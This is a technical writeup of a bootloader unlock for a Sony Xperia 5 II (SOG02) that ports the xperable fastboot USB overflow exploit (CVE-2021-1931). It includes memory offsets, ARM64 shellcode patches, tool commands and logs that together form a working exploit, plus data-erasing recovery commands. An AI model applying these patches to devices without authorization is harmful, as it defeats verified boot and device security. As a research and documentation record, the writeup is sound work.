# Sony Xperia 5 II (SOG02) bootloader unlock — technical writeup

## Result

On 2026-12-26 a KDDI/au Xperia 5 II (SOG02, `pdx206`, SM8250, firmware
`58.0.C.11.160`, bootloader `1320-2827_X_Boot_SM8250_LA1.0.1_Q_51`) was
bootloader-unlocked using a port of j4nn's `xperable` fastboot exploit
(CVE-2021-1931 model).

The same target, `LinuxLoader-q51.pe` blob and memory layout
(`D = 0x100000`) were also tested on an **XQ-AS62** (Xperia 5 II) running
firmware `58.0.A.28.51`, which unlocked successfully as well. This suggests
the q51 target is portable across Xperia 5 II regional firmware variants
that share the same `LA1.0.1_Q_51` bootloader/LinuxLoader build.

Verified after reboot:

```text
unlocked:yes
secure:no
version-bootloader:1320-2827_X_Boot_SM8250_LA1.0.1_Q_51
product:SOG02
```

Boot kernel cmdline:

```text
androidboot.verifiedbootstate=orange
androidboot.vbmeta.device_state=unlocked
```

RPMB commit log:

```text
B: RWDeviceState: Succeed using rpmb!
VB: RWDeviceState: Succeed using rpmb!
```

The unlock was done entirely from fastboot; no code was flashed and the
bootloader image on disk was not modified.

## 1. Why this device needs a different approach

Sony carrier models such as SOG02 normally reject the standard Android
`fastboot flashing unlock` flow. Sony moved device-state handling to its
proprietary SUNTORY TrustZone app, so the Qualcomm keymaster device-state
command returns an error instead of accepting the unlock.

`xperable` avoids that path: it exploits a vulnerability in the fastboot USB
handling of Sony's UEFI LinuxLoader module to get code execution in RAM
during fastboot, then patches the bootloader's own OEM unlock handler so that
`oem unlock Y` writes the unlock flag and commits it to RPMB.

The upstream tool supported older Yoshino/Tama devices (p114/p118:
MSM8998/SDM845). This port adds SM8250 firmware `LA1.0.1_Q_51`.

## 2. Vulnerability and memory layout

CVE-2021-1931 is an overflow in fastboot USB command/download handling.
In this LinuxLoader the fastboot command buffer `U` sits below the
LinuxLoader image `L` in RAM. A single oversized USB bulk-OUT transfer is
received starting at `U`; if the transfer is longer than the gap `D = L - U`,
its tail overwrites LinuxLoader code.

Measurements on SOG02 showed a constant gap:

```text
D = L - U = 0x100000
```

Observed `(L, U)` pairs across boots:

```text
(0x994AB000, 0x993AB000)
(0x994A3000, 0x993A3000)
(0x994B4000, 0x993B4000)
```

The LinuxLoader base is ASLR-randomized in a small range (observed within
`0x994A3000..0x994B4000`), while the `0x100000` gap between the USB buffer and
LinuxLoader stayed constant.

Because transfer byte `i` is written to `U + i = L - 0x100000 + i`, transfer
buffer bytes at file offset `0x100000 + r` land at LinuxLoader RVA `r`.

Target defaults used:

```text
offset = 0x80004    (start of test3 probe blocks inside the USB buffer)
size   = 0x105000   (overwrites LinuxLoader RVAs 0x0..0x4fff)
```

`offset` is not the overflow boundary; the overflow into LinuxLoader begins
at transfer offset `0x100000`. `q51_ll_offset = 0x100000` is therefore the
key mapping constant.

## 3. Recon of `LinuxLoader-q51.pe`

The LinuxLoader PE was extracted from the SOG02 bootloader image (`.sin`).
Section layout:

```text
.text   RVA 0x001000  size 0x099000
.data   RVA 0x09a000  size 0x01c000
.reloc  RVA 0x0b6000  size 0x001000
```

Useful anchors found by string/instruction analysis:

- `"DATA"` literal at RVA `0x7baa5`
- `"Download Finished"` at RVA `0x86a2d`, printed from `0x32eb0`
- `"Handling Cmd"` at RVA `0x86bde`

Fastboot download handler and state:

| Item | RVA |
|---|---|
| Download command handler | `0x36994` |
| `bl 0x43bc` (length of `"DATA"`) | `0x369d4` |
| `bl 0x37df8` (sets `x20 = x0 = 4`) | `0x369d8` |
| `mov x0, x19` (hex argument string) | `0x369e0` |
| `bl 0x4904` (download-size parser helper) | `0x369e4` |
| Return / stage1 continuation | `0x369e8` |
| Download state base | `0xb4f50` |
| State active flag | `state+0x04` |
| Download size | `state+0x18` (`0xb4f68`) |
| Download offset/counter | `state+0x20` (`0xb4f70`) |
| Download buffer pointer | `state+0x38` (`0xb4f88`) |
| Max-download check slot | `state+0x48` (`0xb4f98`) |
| USB receive completion / Download Finished | `0x32e18` / `0x32eb0` |
| "Download Finished" cache-clean patch site | `0x32e98` |
| Flash handler check-skip site | `0x3468c` |
| Flash handler unknown-partition branch | `0x34728` |
| `.text` hole for second-phase shellcode | `0x9907c` |
| OEM unlock handler | `0x590c4` |
| OEM unlock patch site | `0x59128` |
| RPMB state commit helper | `0x1ecb0` |

`x19` in the download handler points to the first hex digit after the
`download:` prefix (`U+9`). The helper `0x4904` normally parses the download
size string and returns it in `x0` to `0x369e8`, which stores it in
`state+0x18` and proceeds to format/respond with `DATA<size>`.

## 4. Probes: finding `D` with test3

`test3` places self-locating code blocks every `0x100` bytes in the USB
transfer. Each block scans forward for a signature (`bl fastboot_fail` at
`0x36a70`, word `0x97ffeebf`), computes the LinuxLoader base and a hit
address, stores them in a label string inside the USB buffer, and jumps into
the `fastboot_fail` call path so the host receives the data as a `FAIL`
response.

Successful device output:

```text
[+] Starting test3 size = 0x105000, offset = 0x80004, cmd = 'download:00000010'
[+] test3 succeeded: distance = 0x104904, hit from 0x0369e4, base = 0x994b4000
```

Interpretation:

- The block hit at transfer offset `0x104904`, i.e. LinuxLoader RVA `0x4904`
  (the helper called from `0x369e4`).
- `distance = D + 0x4904` -> `D = 0x100000`.
- `hit from = 0x369e4` matches the `bl 0x4904` call site.

(One quirk: the response to the first large transfer times out; the host
retries with the short 17-byte command and receives the response.)

## 5. First phase: leaking the base and preparing the payload upload

### What failed first

The initial test4 payload filled the overwritten low range (`RVA 0..0x4fff`)
with `ret` instructions and stub blocks, following the p114/p118 style. That
broke the stock fastboot response path: the formatter at `0x390f4` calls low
helpers (`0x2800`, `0x282c`, `0x3cfc`, `0x4474`) and the response path calls
`0x43bc` (strlen-like) and `0x32c0` (copy/format). With those overwritten by
`ret`/stubs, the handler hung and the phone had to be force-rebooted.

### Working design

The key fix is to preserve the original LinuxLoader bytes in the overflow
region and patch only the download-size helper at `0x4904`.

Before `setup_test4()` is called, the host has already loaded
`LinuxLoader-q51.pe` into the transfer buffer via `load_pe()`. So the target
does:

1. Copy original image bytes `buff[0..0x4fff]` to transfer offsets
   `0x100000..0x104fff`. The overflow writes those exact original bytes back
   over LinuxLoader RVAs `0x0..0x4fff`.
2. Replace RVA `0x4904` with a small handler (all other low RVAs stay stock).

Handler behavior (19 words at `0x4904`):

```asm
ubfx w11, w30, #0, #12          ; LR low 12 bits
mov  w12, #0x9e8
cmp  w11, w12
b.ne ret                        ; only act on return address 0x369e8
mov  x11, #0x69e8               ; x11 = 0x369e8
movk x11, #3, lsl #16
sub  x14, x30, x11              ; x14 = LinuxLoader base
adrp x13, #0xb4000
add  x13, x13, #0xf88           ; &state->buf (0xb4f88)
ldr  x12, [x13]                 ; save original buffer pointer
str  x14, [x13]                 ; state->buf = LinuxLoader base
mov  w15, #0x1111
movk w15, #0x1111, lsl #16
add  x15, x14, x15              ; marker = base + 0x11111111
stp  x15, x12, [x19]            ; [U+9] = marker, [U+0x11] = saved buf ptr
ldr  w0, literal                ; w0 = payloadsize (0x9a000)
ret                             ; back to 0x369e8
```

Then the stock handler continues:

- stores `x0 = 0x9a000` in `state+0x18`;
- runs the intact formatter and response path;
- `0x43bc` computes the length of the marker string at `x19` (`U+9`): the
  marker is `base+0x11111111`, whose little-endian bytes are
  `11 xx xx aa 00 00 00 00`, so the length is 4;
- `0x32c0` copies those 4 bytes into the response after `"DATA"`;
- host receives `DATA 11 xx xx aa` and computes
  `base = u32(bytes) - 0x11111111` (e.g. `0xaa5c5111 - 0x11111111 =
  0x994b4000`).

The saved original buffer pointer stored at `U+0x11` is consumed later by the
second-phase shellcode (see below).

### Payload upload and cache maintenance

The host loads the PE at the leaked LinuxLoader base, applies the patch set,
and sends `payloadsize` (`0x9a000`) bytes. Because `state+0x38` now points to
the LinuxLoader base, the download payload overwrites the running LinuxLoader
image with the patched PE.

The patched PE includes a cache-maintenance patch at `0x32e98` in the
"Download Finished" path:

```asm
ldr  x0, [x21, #0x38]     ; buffer base (LinuxLoader base)
add  x1, x0, x8           ; end = base + size
loop:
dc   civac, x0
add  x0, x0, #4
cmp  x0, x1
b.lt loop
dsb  sy
ic   iallu
isb
```

This makes the newly uploaded code visible to instruction fetch.

### Second phase: base/USB report

The host then sends `flash:fb`. The patched flash handler:

- skips permission/lock checks at `0x3468c`;
- branches from the unknown-partition path `0x34728` to shellcode at `0x9907c`.

The shellcode:

1. cleans/invalidates caches over `base..base+0x9a000`;
2. loads the saved original buffer pointer from `[x19+0xb]` (in the flash
   handler `x19` is `U+6`, so `U+0x11`), and stores it to `base+0xb4f90`
   (`state+0x40`);
3. manually formats the hex string `"<base>/<usb>"` at `sp+0x30`;
4. branches to the existing fail path `0x34650` (`fastboot_fail`).

Host output:

```text
FAIL994b4000/993b4000
LinuxLoader @ 0x994b4000 patched successfully (usb buff @ 0x993b4000, distance = 0x00100000)
```

## 6. OEM unlock handler patch

At `0x59128` the original code branches based on whether the device is
already unlocked and then validates the unlock-code string. The patch
replaces 12 instructions:

```asm
ldrb  w2, [x19, #1]        ; 'Y' = 0x59, 'X' = 0x58
sub   w2, w2, #0x58        ; Y -> 1, X -> 0
cmp   w2, #1
b.hi  0x591a4              ; invalid argument -> fail path
adrp  x1, #0xad000
add   x1, x1, #0x500
strb  w2, [x1, #0xd]       ; bootloader state flag byte at 0xad50d
mov   w2, #0x998
mov   w0, #1
bl    0x1ecb0              ; commit state to RPMB
cbnz  w0, 0x59114          ; commit failed -> error path
b     0x5919c              ; existing OKAY/success tail
```

Here `x19` points to the argument string where the `X`/`Y` character is at
offset 1 (same convention as upstream p118). Task `oem unlock Y` then returns
`OKAY` and commits unlock state 1 to RPMB; `oem unlock X` commits 0.

`getvar unlocked` may still report `no` in the same boot session (the value
is cached at boot); after a reboot the persisted state reports `unlocked:yes`.

## 7. Reliability testing

All tests were run on the physical SOG02 over fastboot USB.

- `test4` succeeded 7/7 times across fresh `reboot-bootloader` cycles.
- Observed bases across runs included `0x994a3000`, `0x994ab000`,
  `0x994b4000`; `distance` stayed `0x00100000` every time.
- `test5` (using the same preserved-PE first-phase payload with marker
  addend `0x369e8`) succeeded once on a fresh boot.
- The standard explicit two-step xperable flow was validated end-to-end and
  the device reported `unlocked:yes` after reboot:
  ```text
  .\xperable.exe -v -v -v -V -V -B -U -4
  .\xperable.exe -c "oem unlock Y" -1 -c reboot -1
  ```
  ```text
  [+] Got LinuxLoader base addr 0x994a3000 (0xaa5b4111)
  [+] LinuxLoader @ 0x994a3000 patched successfully (usb buff @ 0x993a3000, distance = 0x00100000)
  [+] Starting test1 ... cmd = 'oem unlock Y' ... OKAY
  [+] Starting test1 ... cmd = 'reboot' ... OKAY
  ```
- The release batch wrapper runs the same two commands but pauses for Y/N
  confirmation between the RAM patch step and the unlock/reboot step.

## 8. Caveats / operational notes

- The exploit is RAM-only and volatile. Do not reboot between `test4` and
  `oem unlock Y`; run the unlock and reboot commands immediately after the
  test4 success (the batch wrapper prompts to do this).
- The first response after the `0x105000`-byte transfer normally times out
  (5 s). The host automatically retries with the short 17-byte command, which
  receives the `DATA` marker response. Seeing one timeout log line is normal.
- If a fastboot handler ever hangs, recover by holding Power until reset, then
  hold the fastboot/Volume key to return to fastboot.
- **"Device is corrupt" after downgrade / relock (rollback protection):**
  tested sequence: originally on 58.2.x firmware -> flashed older 58.0
  fastboot/bootloader (58.0 has no rollback prevention on this exploit path)
  -> unlocked with q51 exploit -> flashed older firmware -> relocked. After
  relocking, the bootloader rejected the older firmware via rollback
  protection before Android/userdata loaded. Erasing userdata/metadata does
  not bypass rollback protection, and the generic community
  unlock -> downgrade -> relock vbmeta-index reset did not work with the
  exploit's direct-state relock path. Recovery: flash firmware at or above the
  originally installed version/rollback index (e.g. restore the 58.2.x stock
  firmware) via Newflasher/Emma/Xperia Companion.
- **Unbootable slot / userdata-encryption recovery (separate, tested):**
  failed boot attempts can also leave the active slot marked unbootable. On
  SOG02:
  1. `fastboot set_active a` cleared `slot-unbootable:a`.
  2. `fastboot reboot fastboot` (fastbootd) + `fastboot erase metadata`
     invalidated old encryption metadata and restored bootability.
  This erases old userdata and does not bypass rollback protection.
- **Unbootable slot / userdata-encryption recovery (tested):** a separate
  failure mode after unlock/re-lock toggling is undecryptable old userdata,
  which can mark the active slot unbootable. On SOG02:
  1. `fastboot set_active a` cleared `slot-unbootable:a`.
  2. `fastboot reboot fastboot` (fastbootd) + `fastboot erase metadata`
     invalidated the old encryption metadata and restored bootability.
  This erases old userdata and does not bypass rollback protection.
- The unlock state is stored in RPMB via the bootloader's own commit path, so
  it persists across reboots and firmware-independent of this exploit tool.
